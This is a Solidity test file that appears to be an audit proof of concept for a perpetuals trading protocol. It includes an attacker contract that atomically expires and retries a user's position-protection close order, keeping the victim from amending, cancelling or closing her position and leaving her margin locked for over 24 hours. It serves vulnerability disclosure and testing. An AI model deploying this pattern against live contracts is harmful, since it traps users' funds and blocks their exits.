// SPDX-License-Identifier: AGPL-3.0
pragma solidity 0.8.35;

import {PositionProtectionTest} from "./PositionProtectionBase.sol";
import {CfdTypes} from "@plether/perps/CfdTypes.sol";
import {OrderV3Types} from "@plether/perps/OrderV3Types.sol";
import {IOrderLifecycleBook} from "@plether/perps/interfaces/IOrderLifecycleBook.sol";
import {IOrderRouterAdminHost} from "@plether/perps/interfaces/IOrderRouterAdminHost.sol";
import {IOrderRouterErrors} from "@plether/perps/interfaces/IOrderRouterErrors.sol";
import {IPerpsKeeper} from "@plether/perps/interfaces/IPerpsKeeper.sol";
import {IPositionProtectionActions} from "@plether/perps/interfaces/IPositionProtectionActions.sol";
import {PositionProtectionTypes} from "@plether/perps/interfaces/PositionProtectionTypes.sol";

/// @dev Both calls execute in one production-reachable transaction. No EOA can
///      amend the protection between the expiry callback and the fresh retry.
contract AtomicProtectionRetryAttacker {

    function executeFailedCloseAndRetry(
        IPerpsKeeper keeper,
        IPositionProtectionActions protectionActions,
        uint64 liveOrderId,
        uint64 protectionId,
        bytes[] calldata pythUpdateData
    ) external payable returns (OrderV3Types.ExecutionResult memory result, uint64 retryOrderId) {
        result = keeper.executeOrder{value: msg.value}(liveOrderId, pythUpdateData);
        retryOrderId = protectionActions.retryPositionProtectionClose(protectionId);
    }

    function expireAndRetry(
        IPerpsKeeper keeper,
        IPositionProtectionActions protectionActions,
        uint64 expiredOrderId,
        uint64 protectionId
    ) external returns (uint64 retryOrderId) {
        keeper.expireOrder(expiredOrderId);
        retryOrderId = protectionActions.retryPositionProtectionClose(protectionId);
    }

}

contract PocTest is PositionProtectionTest {

    function test_permissionless_protection_retry_consumes_latched_state_AtomicRetryCanBlockOwnerRecoveryAndExitForMoreThan24Hours() public {
        _startRecordingLogs();
        // One hour is an explicitly valid production configuration. Using the
        // maximum makes the 24-hour impact visible with only 24 real cycles.
        IOrderRouterAdminHost.RouterConfig memory config = _routerConfig();
        config.maxExecutionWindowSeconds = 1 hours;
        _setRouterConfig(config);
        _refreshMark(MARK_PRICE);

        _open(ALICE, CfdTypes.Side.LONG, POSITION_SIZE, POSITION_MARGIN_ASSETS, MARK_PRICE);

        // The original close cannot execute under this stale ceiling. The
        // intended recovery is for Alice to amend it while status == Latched.
        PositionProtectionTypes.PositionProtectionParams memory params = _params(LONG_TAKE_PROFIT, 0);
        params.closeLimits.maxExecutionNotionalAssets = 1e6;

        vm.prank(ALICE);
        uint64 protectionId = protectionActions.createPositionProtection(params);
        uint64 liveAttemptId = _triggerAt(protectionId, LONG_TAKE_PROFIT);
        (, uint256 marginLockedBeforeAttack,,,,,) = engine.positions(ALICE);
        uint256 attackStartedAt = vm.getBlockTimestamp();

        AtomicProtectionRetryAttacker attacker = new AtomicProtectionRetryAttacker();

        // Prove that the retained ceiling really makes the close terminally
        // fail, then consume the resulting Latched state in the same attacker
        // transaction. This is the race; expiry is only one repeatable source
        // of the same transient state.
        uint64 failedAttemptId = liveAttemptId;
        bytes[] memory executionData = _mockPythUpdateData(LONG_TAKE_PROFIT);
        OrderV3Types.ExecutionResult memory failedResult;
        (failedResult, liveAttemptId) = attacker.executeFailedCloseAndRetry(
            IPerpsKeeper(address(router)), protectionActions, failedAttemptId, protectionId, executionData
        );
        assertEq(uint8(failedResult.status), uint8(OrderV3Types.LifecycleStatus.Failed), "bounded close must fail");
        assertEq(
            uint8(failedResult.terminalReason),
            uint8(OrderV3Types.TerminalReason.ConstraintViolation),
            "execution-notional ceiling must terminally reject the close"
        );
        OrderV3Types.CompactOutcome memory failedOutcome =
            _verifiedOutcome(IOrderLifecycleBook(address(router.lifecycleBook())), failedAttemptId);
        assertEq(
            uint8(failedOutcome.failedConstraint),
            uint8(OrderV3Types.ConstraintKind.ExecutionNotional),
            "receipt must identify the stale execution-notional ceiling"
        );
        assertEq(
            uint8(protectionViews.getPositionProtection(protectionId).status),
            uint8(PositionProtectionTypes.PositionProtectionStatus.Triggered),
            "attacker atomically consumes the first failed attempt's Latched state"
        );
        _assertPendingCloseLimits(liveAttemptId, params.closeLimits);

        // At every public deadline, the attacker atomically expires the child
        // (which relatches the protection) and consumes that Latched state by
        // creating the next child. Alice has no transaction boundary in which
        // she can call amendLatchedPositionProtectionCloseLimits.
        for (uint256 cycle; cycle < 24; ++cycle) {
            uint64 deadline = router.lifecycleBook().orderTiming(liveAttemptId).executionDeadline;
            vm.warp(uint256(deadline) + 1);

            liveAttemptId =
                attacker.expireAndRetry(IPerpsKeeper(address(router)), protectionActions, liveAttemptId, protectionId);

            PositionProtectionTypes.PositionProtectionView memory protection =
                protectionViews.getPositionProtection(protectionId);
            assertEq(
                uint8(protection.status),
                uint8(PositionProtectionTypes.PositionProtectionStatus.Triggered),
                "attacker immediately consumes the Latched amendment state"
            );
            assertEq(protection.linkedOrderId, liveAttemptId, "fresh hostile retry stays live");
            _assertPendingCloseLimits(liveAttemptId, params.closeLimits);
        }

        assertGt(
            vm.getBlockTimestamp() - attackStartedAt, 24 hours, "close path has remained blocked for over 24 hours"
        );

        PositionProtectionTypes.CloseFinancialLimits memory executableLimits =
            PositionProtectionTypes.CloseFinancialLimits({
                maxExecutionNotionalAssets: 25_000e6,
                maxGrossAccountDebitAssets: 25_000e6,
                maxActionChargeAssets: 25_000e6,
                maxExplicitFeesAssets: 25_000e6
            });

        vm.prank(ALICE);
        vm.expectRevert(IOrderRouterErrors.OrderRouter__ProtectionNotLatched.selector);
        protectionActions.amendLatchedPositionProtectionCloseLimits(protectionId, executableLimits);

        vm.prank(ALICE);
        vm.expectRevert(IOrderRouterErrors.OrderRouter__ProtectionNotArmed.selector);
        protectionActions.cancelPositionProtection(protectionId);

        OrderV3Types.OrderRequest memory manualClose = _manualCloseRequest(CfdTypes.Side.LONG);
        vm.prank(ALICE);
        vm.expectRevert(IOrderRouterErrors.OrderRouter__ProtectionActive.selector);
        router.commitOrder(manualClose);

        vm.prank(ALICE);
        vm.expectRevert(IOrderRouterErrors.OrderRouter__ProtectionNotArmed.selector);
        protectionActions.cancelPositionProtectionAndCommitClose(protectionId, manualClose);

        (uint256 remainingSize, uint256 lockedMarginAssets,,,,,) = engine.positions(ALICE);
        assertEq(remainingSize, POSITION_SIZE, "the full position remains involuntarily open");
        assertEq(lockedMarginAssets, marginLockedBeforeAttack, "the position margin remains locked");
        assertGt(lockedMarginAssets, 0, "the attack keeps nonzero user funds in the position");
        assertEq(router.pendingOrderCounts(ALICE), 1, "the attacker keeps one impossible close live");
    }

}

